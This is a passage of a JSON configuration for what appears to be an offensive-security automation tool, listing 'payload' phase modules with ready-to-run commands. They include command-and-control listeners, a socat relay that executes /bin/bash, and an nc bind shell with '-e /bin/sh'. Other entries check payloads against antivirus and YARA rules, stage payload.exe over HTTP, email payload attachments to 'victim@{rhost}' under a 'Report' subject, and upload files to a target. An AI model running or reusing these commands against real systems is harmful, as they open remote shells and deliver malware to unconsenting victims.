          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Plain Listener",
          "label": "Plain Listener",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_c2_configuration_plain_listener_ncat.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "ncat",
          "args": [
            "-lvnp",
            "{lport}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "TLS Listener",
          "label": "TLS Listener",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_c2_configuration_tls_listener_ncat.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "ncat",
          "args": [
            "-lvnp",
            "{lport}",
            "--ssl"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "TCP Relay",
          "label": "TCP Relay",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_c2_configuration_tcp_relay_socat.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "socat",
          "args": [
            "TCP-LISTEN:{lport},reuseaddr,fork",
            "EXEC:/bin/bash"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Listener Cert Generate",
          "label": "Listener Cert Generate",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_c2_configuration_listener_cert_generate_openssl.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "openssl",
          "args": [
            "req",
            "-x509",
            "-newkey",
            "rsa:4096",
            "-keyout",
            "{artifacts}/key.pem",
            "-out",
            "{artifacts}/cert.pem",
            "-days",
            "365",
            "-nodes",
            "-subj",
            "/CN={lhost}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Bind Handler",
          "label": "Bind Handler",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_c2_configuration_bind_handler_pwncat_cs.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "pwncat-cs",
          "args": [
            "-lp",
            "{lport}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Listener Verify",
          "label": "Listener Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_c2_configuration_listener_verify_ss.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "ss",
          "args": [
            "-tlnp"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "C2 Endpoint Health",
          "label": "C2 Endpoint Health",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_c2_configuration_c2_endpoint_health_curl.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "--connect-timeout",
            "5",
            "http://{lhost}:{lport}/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.evasion-testing",
      "phase": "payload",
      "label": "EVASION TESTING",
      "summary": "Test artifacts against signatures and heuristic detection",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "binary",
          "type": "file",
          "required": true
        }
      ],
      "operations": [
        {
          "name": "Signature Scan",
          "label": "Signature Scan",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_evasion_testing_signature_scan_yara.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "yara",
          "args": [
            "-r",
            "{asset:yara/tsec-payloads.yar}",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Recursive Rule Scan",
          "label": "Recursive Rule Scan",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_evasion_testing_recursive_rule_scan_yara.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "yara",
          "args": [
            "-r",
            "-s",
            "{asset:yara/tsec-payloads.yar}",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Flagged Strings",
          "label": "Flagged Strings",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_evasion_testing_flagged_strings_strings.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "strings",
          "args": [
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Suspicious Imports",
          "label": "Suspicious Imports",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_evasion_testing_suspicious_imports_objdump.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "objdump",
          "args": [
            "-x",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Binary Hardening",
          "label": "Binary Hardening",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_evasion_testing_binary_hardening_checksec.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "checksec",
          "args": [
            "file",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Fuzzy Hash",
          "label": "Fuzzy Hash",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_evasion_testing_fuzzy_hash_ssdeep.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "ssdeep",
          "args": [
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Static Hash",
          "label": "Static Hash",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_evasion_testing_static_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "AV Baseline Scan",
          "label": "AV Baseline Scan",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_evasion_testing_av_baseline_scan_clamscan.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "clamscan",
          "args": [
            "--no-summary",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Packer Detect",
          "label": "Packer Detect",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_evasion_testing_packer_detect_rabin2.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "rabin2",
          "args": [
            "-I",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "UPX Unpack Test",
          "label": "UPX Unpack Test",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_evasion_testing_upx_unpack_test_upx.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "upx",
          "args": [
            "-d",
            "-o",
            "{artifacts}/unpacked.bin",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Behaviour Trace",
          "label": "Behaviour Trace",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_evasion_testing_behaviour_trace_strace.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "strace",
          "args": [
            "-f",
            "-o",
            "{artifacts}/evade_trace.txt",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Format Confirm",
          "label": "Format Confirm",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_evasion_testing_format_confirm_file.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.staging-server",
      "phase": "payload",
      "label": "STAGING SERVER",
      "summary": "Serve payloads over HTTP for staged delivery",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "port",
          "type": "port",
          "required": true
        },
        {
          "key": "path",
          "type": "path",
          "required": true
        }
      ],
      "operations": [
        {
          "name": "HTTP Server",
          "label": "HTTP Server",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_staging_server_http_server_python3.txt",
          "inputs": [
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "-m",
            "http.server",
            "{port}",
            "--directory",
            "{path}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "PHP Server",
          "label": "PHP Server",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_staging_server_php_server_php.txt",
          "inputs": [
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "php",
          "args": [
            "-S",
            "0.0.0.0:{port}",
            "-t",
            "{path}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Delivery Check",
          "label": "Delivery Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_staging_server_delivery_check_curl.txt",
          "inputs": [
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "-I",
            "http://127.0.0.1:{port}/payload.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Fetch Test",
          "label": "Fetch Test",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_staging_server_fetch_test_wget.txt",
          "inputs": [
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "wget",
          "args": [
            "http://127.0.0.1:{port}/payload.exe",
            "-O",
            "-",
            "-q"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "TLS Staging Server",
          "label": "TLS Staging Server",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_staging_server_tls_staging_server_openssl.txt",
          "inputs": [
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "openssl",
          "args": [
            "s_server",
            "-quiet",
            "-accept",
            "{port}",
            "-cert",
            "{artifacts}/cert.pem",
            "-key",
            "{artifacts}/key.pem"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "TLS Delivery Listener",
          "label": "TLS Delivery Listener",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_staging_server_tls_delivery_listener_ncat.txt",
          "inputs": [
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "ncat",
          "args": [
            "-lvnp",
            "{port}",
            "--ssl",
            "--ssl-cert",
            "{artifacts}/cert.pem",
            "--ssl-key",
            "{artifacts}/key.pem"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Upload Staging Server",
          "label": "Upload Staging Server",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_staging_server_upload_staging_server_python3.txt",
          "inputs": [
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "-m",
            "http.server",
            "{port}",
            "--directory",
            "{path}",
            "--bind",
            "0.0.0.0"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Staging Inventory",
          "label": "Staging Inventory",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_staging_server_staging_inventory_ls.txt",
          "inputs": [
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "ls",
          "args": [
            "-la",
            "{path}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Staged Artifact Hash",
          "label": "Staged Artifact Hash",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_staging_server_staged_artifact_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{path}/payload.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Range Request Probe",
          "label": "Range Request Probe",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_staging_server_range_request_probe_curl.txt",
          "inputs": [
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "-r",
            "0-99",
            "http://127.0.0.1:{port}/payload.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "MIME Header Probe",
          "label": "MIME Header Probe",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_staging_server_mime_header_probe_curl.txt",
          "inputs": [
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-skI",
            "http://127.0.0.1:{port}/payload.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Staging Port Verify",
          "label": "Staging Port Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_staging_server_staging_port_verify_ss.txt",
          "inputs": [
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "ss",
          "args": [
            "-tlnp"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.delivery-preparation",
      "phase": "payload",
      "label": "DELIVERY PREPARATION",
      "summary": "Prepare and test delivery of payload artifacts to targets",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "payload",
          "type": "file",
          "required": true
        },
        {
          "key": "rhost",
          "type": "target",
          "required": true
        },
        {
          "key": "rport",
          "type": "port",
          "required": true
        },
        {
          "key": "lport",
          "type": "port",
          "required": true
        }
      ],
      "operations": [
        {
          "name": "SMTP Delivery",
          "label": "SMTP Delivery",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_delivery_preparation_smtp_delivery_swaks.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "swaks",
          "args": [
            "--to",
            "victim@{rhost}",
            "--server",
            "{rhost}:{rport}",
            "--attach",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Mail Delivery",
          "label": "Mail Delivery",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_delivery_preparation_mail_delivery_sendemail.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "sendemail",
          "args": [
            "-t",
            "victim@{rhost}",
            "-s",
            "{rhost}:{rport}",
            "-a",
            "{payload}",
            "-u",
            "Report",
            "-m",
            "See attached"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Archive Payload",
          "label": "Archive Payload",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_delivery_preparation_archive_payload_zip.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "zip",
          "args": [
            "-e",
            "-P",
            "infected",
            "payload.zip",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "MIME Attach",
          "label": "MIME Attach",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_delivery_preparation_mime_attach_mpack.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "mpack",
          "args": [
            "-s",
            "Report",
            "{payload}",
            "victim@{rhost}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Web Drop Upload",
          "label": "Web Drop Upload",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_delivery_preparation_web_drop_upload_curl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "-F",
            "file=@{payload}",
            "http://{rhost}:{rport}/upload"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Web Drop Verify",
          "label": "Web Drop Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_delivery_preparation_web_drop_verify_curl.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-skI",
            "http://{rhost}:{rport}/payload.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Direct Port Push",
          "label": "Direct Port Push",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_delivery_preparation_direct_port_push_nc.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "nc",
          "args": [
            "-w",
            "10",
            "-n",
            "-l",
            "{lport}",
            "-k",
            "-e",
            "/bin/sh"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Pre Transfer Hash",
          "label": "Pre Transfer Hash",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_delivery_preparation_pre_transfer_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
